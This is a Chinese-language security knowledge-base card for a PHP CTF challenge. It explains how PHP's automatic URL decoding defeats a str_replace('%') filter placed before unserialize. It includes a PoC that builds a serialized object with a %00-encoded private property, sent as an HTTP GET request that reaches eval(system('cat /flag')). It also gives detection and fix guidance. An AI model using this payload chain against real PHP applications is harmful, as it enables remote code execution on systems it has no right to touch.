---
id: web-php-deserialization-get-url-decode-percent-filter-null-byte
title: $_GET 已 URL 解码使 str_replace('%') 黑名单失效：%00 空字节构造私有属性直达 unserialize→eval
type: scenario
domain: web
path: web/php/deserialization
technique: php-get-url-decode-before-percent-strreplace-bypass
tags:
- php
- deserialization
- url-decode
- filter-bypass
- null-byte
- private-property
- eval
- ctf
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-10'
updated: '2026-12-10'
verification:
  verified_by: verifier-V1022
  verified_at: '2026-12-10T04:04:12+08:00'
  notes: 已对照原文核对：$_GET 在填充前完成 URL 解码，str_replace("%","nonono",$payload) 只匹配字面 % 因此失效；Genshin_impact 私有属性 $value 序列化键为 \0Genshin_impact\0value，URL 中 %00 解码后构成合法私有属性；__destruct 中 eval($this->value) 触发 RCE，均与原文及 PoC 一致。卡内 PoC 的 s:20 长度与值长度自洽。未验证点：未在本地 PHP 复现（未运行 PoC）；二次编码/QUERY_STRING 边界为原理层补充。confidence medium 合理。CTF 题无组件版本，未设 affected_versions。
url: /docs/web/php/deserialization/web-php-deserialization-get-url-decode-percent-filter-null-byte/
draft: false
kb_aliases:
- 百分号过滤失效
- str_replace % 绕过
- URL 解码先于过滤
- GET 空字节绕过
- 私有属性空字节序列化
- Genshin_impact eval
---

## 一句话结论

应用从 `$_GET` 取 `payload` 后执行 `str_replace("%", "nonono", $payload)` 再 `unserialize`：PHP 在填充 `$_GET` 前已完成 URL 解码，过滤器看到的字符串里根本不存在字面 `%`，黑名单形同虚设；攻击者直接发送 URL 编码的序列化串（其中 `%00` 解码为 NUL，用于构造 `\0类名\0属性名` 的私有属性），即可实例化带危险 `__destruct/__wakeup` 的类（本题 `Genshin_impact::__destruct` 中 `eval($this->value)`）执行任意 PHP 代码。

## 原理

- **解码顺序**：PHP 解析查询串时对参数名和值各做一次 URL 解码后才放入 `$_GET`。应用代码里 `str_replace("%", ...)` 匹配的是「解码后」的字符串；攻击者按要求 URL 编码发送 `%00`、`%22`、`%7B` 等，进入应用时已变成真正的 NUL/引号/花括号，字符串中不含 `%` 字符，替换不会发生。
- **过滤器假设错误**：该黑名单的隐含假设是「payload 里保留着 URL 编码形态」，想阻止 `%00` 等编码字节；但解码先于过滤，过滤器只能命中字面百分号（例如攻击者二次编码 `%2500` 才会留下 `%00` 被替换掉）。因此黑名单对「一次编码的任意字节」完全无效。
- **私有属性的序列化格式**：PHP 序列化私有属性时键名为 `\0类名\0属性名`（三部分以 NUL 分隔）；在 URL 中 NUL 写作 `%00`，PHP 自动解码后正好构成合法私有属性键，`unserialize` 能正确还原对象属性。
- **利用落点**：本题类 `Genshin_impact` 的 `__destruct()` 执行 `eval($this->value)`，因此把 `$value` 设为 `system('cat /flag');` 即可 RCE。对象在脚本结束、引用释放时触发析构，payload 在 `unserialize` 返回后自然触发。
- **成立边界**：仅当过滤器直接作用在 `$_GET/$_POST/$_COOKIE` 值（或其它已自动解码的输入）上时；若应用在过滤前自己保留原始查询串（`QUERY_STRING`）或进行了二次编码检查，则需要重新评估。PHP 对输入只解码一次，二次编码的载荷不会在 PHP 侧还原为特殊字符。

## 触发条件

- `unserialize` 的输入来自 `$_GET/$_POST` 等已自动 URL 解码的超全局，且中间过滤只做 `str_replace("%", ...)` 之类的字面百分号替换；
- 目标 PHP 应用中存在可利用的类（危险 `__destruct/__wakeup/__toString`，本题为 `__destruct` 内 `eval`）；
- 需要传递 NUL 等特殊字节构造私有属性或属性名；
- 无 `unserialize` 类白名单/签名校验。

## 利用步骤

1. 审计输入链：确认 `unserialize` 前只有基于 `%` 字面量的替换，且参数来自 `$_GET/$_POST`（已解码）。
2. 在本地 PHP 中定义与目标一致的类，构造恶意对象（`$value = "system('cat /flag');"`），`serialize` 后用 `urlencode` 生成完整 payload（`\0` 会编码为 `%00`）。
3. 作为 GET 参数发送：PHP 解码后得到含真实 NUL 的序列化串，`str_replace("%")` 不命中任何字符。
4. `unserialize` 还原对象，脚本结束触发 `__destruct` → `eval` 执行命令并回显/落地。
5. 若被二次编码规则拦截，改用应用层其它解码点（如 base64/urldecode 参数）配合，或寻找不经该过滤的输入通道。

## PoC

```php
<?php
// 在本地按目标类结构生成 payload
class Genshin_impact {
    private $value;
    public function __construct($v) { $this->value = $v; }
}
$a = new Genshin_impact("system('cat /flag');");
echo urlencode(serialize($a));
// 输出形如：O%3A13%3A%22Genshin_impact%22%3A1%3A%7Bs%3A20%3A%22%00Genshin_impact%00value%22%3B...%7D
```

```http
GET /?payload=O%3A13%3A%22Genshin_impact%22%3A1%3A%7Bs%3A20%3A%22%00Genshin_impact%00value%22%3Bs%3A20%3A%22system(%27cat%20%2Fflag%27)%3B%22%3B%7D HTTP/1.1
Host: target
```

```text
服务端实际收到的 payload（解码后）：
O:13:"Genshin_impact":1:{s:20:"\0Genshin_impact\0value";s:20:"system('cat /flag');";}
str_replace("%","nonono",...) 不命中任何字符 -> unserialize -> __destruct -> eval -> 命令执行
```

## 变体与关联

- [[web-php-variable-name-normalization-waf-bypass]] 讨论同类「PHP 先解码、WAF 按原始字节匹配」的解析差异，但目标是变量名规范化；本卡的过滤点在应用层 `str_replace('%')`，利用点是值中的 NUL 私有属性。
- [[web-php-deserialization-s-hex-null-shortening-location-escape]] 用 `\00` 缩短长度逃逸（S 十六进制表示）；[[web-php-deserialization-str-replace-length-lengthening-pop-eval]] 用替换变长逃逸；本卡不改变长度，只绕过百分号黑名单。
- 变体：过滤 `str_replace(["%","\0"], ...)` 时，改用 `S` 十六进制格式（`\00` 不依赖字面 NUL）或数组/对象序列化差异；过滤 `php://` 等词时结合大小写/编码变形。
- 边界：过滤器若作用于原始 `QUERY_STRING`、做了二次解码或使用正则匹配编码形态，则本手法失效；PHP 8 对 `unserialize` 的类实例化仍可触发魔术方法，但业务代码需可达。

## 检测与防御

- 修复过滤逻辑：对已解码的字节做检查（如 `strpos($payload, "\0") !== false` 直接拒绝），不要假设输入保留 URL 编码形态；使用 `filter_input` + 严格类型/长度/字符集白名单。
- 根除反序列化：对不可信输入禁用 `unserialize`，改用 `json_decode`；必须反序列化时使用 `allowed_classes` 白名单与签名（HMAC）。
- 审计：搜索 `unserialize($_GET/$_POST/$_COOKIE` 及其前置的 `str_replace`/`preg_replace` 过滤，重点看魔术方法里是否有 `eval/system/include/file_put_contents` 等 sink。
- WAF/RASP：同时检查原始与解码后形态，并对含 NUL 的参数值告警。
